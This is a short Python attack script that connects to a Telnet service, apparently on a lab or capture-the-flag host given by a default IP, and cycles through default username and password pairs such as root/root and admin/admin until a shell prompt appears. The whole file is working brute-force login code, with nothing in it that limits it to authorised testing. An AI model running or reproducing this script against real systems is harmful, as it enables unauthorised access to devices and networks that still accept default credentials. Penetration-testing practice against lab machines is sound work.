#!/usr/bin/env python3
import socket
import sys
import time

target = sys.argv[1] if len(sys.argv) > 1 else "10.129.125.16"
port = 23

# Try common credentials
credentials = [
    ("root", "root"),
    ("admin", "admin"),
    ("user", "user"),
    ("root", "password"),
    ("admin", "password"),
]

try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)
    sock.connect((target, port))
    
    # Receive initial data
    time.sleep(1)
    initial = sock.recv(1024)
    print("Banner:", initial.decode('utf-8', errors='ignore'))
    
    # Try credentials
    for username, password in credentials:
        print(f"\nTrying {username}/{password}...")
        sock.sendall(f"{username}\n".encode())
        time.sleep(0.5)
        response = sock.recv(1024)
        print("Response:", response.decode('utf-8', errors='ignore'))
        
        sock.sendall(f"{password}\n".encode())
        time.sleep(0.5)
        response = sock.recv(1024)
        print("Response:", response.decode('utf-8', errors='ignore'))
        
        # Check if login successful (look for common success indicators)
        if b"#" in response or b"$" in response or b"Login correct" in response:
            print(f"\n[+] SUCCESS! Credentials: {username}/{password}")
            break
    
    sock.close()
    
except Exception as e:
    print(f"Error: {e}")